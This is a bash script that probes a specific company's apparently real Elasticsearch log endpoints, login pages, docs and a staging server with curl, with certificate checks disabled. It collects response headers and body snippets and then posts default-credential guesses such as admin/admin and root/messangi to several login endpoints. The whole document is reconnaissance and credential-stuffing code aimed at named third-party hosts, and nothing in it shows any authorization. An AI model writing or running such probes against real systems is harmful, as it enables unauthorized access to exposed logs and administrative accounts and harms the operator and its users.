#!/bin/bash
o=out.txt; > $o
p(){ echo "== $1" >> $o; curl -sk --max-time 20 -D /tmp/h -o /tmp/o "$1" || true; grep -iE '^HTTP|^server|^content-type|^location|^allow' /tmp/h >> $o; echo "BODY: $(head -c 250 /tmp/o | tr -d '\n')" >> $o; }
pl(){ echo "== POST $1" >> $o; curl -sk --max-time 20 -X POST -H 'Content-Type: application/json' -d "${2:-{\}}" -D /tmp/h -o /tmp/o "$1" || true; grep -iE '^HTTP|^server|^content-type|^www-auth' /tmp/h >> $o; echo "BODY: $(head -c 250 /tmp/o | tr -d '\n')" >> $o; }
p https://elastic.messangi.me/missandei/v3/mlog
p https://elastic.messangi.me/missandei/v3/mlog/count
p https://elastic.messangi.me/kingslanding/v3/mlog
p https://elastic.messangi.me/kingslanding/v2/mlog
p https://elastic.messangi.me/kingslanding/login
p https://staging-aws.messangi.me/
p https://staging-aws.messangi.me/kingslanding/login
p https://staging-aws.messangi.me/kingslanding/docs
pl https://staging-aws.messangi.me/kingslanding/login '{"username":"admin","password":"admin"}'
pl https://staging-aws.messangi.me/kingslanding/login '{"username":"root","password":"messangi"}'
pl https://elastic.messangi.me/kingslanding/login '{"username":"admin","password":"admin"}'
cat $o
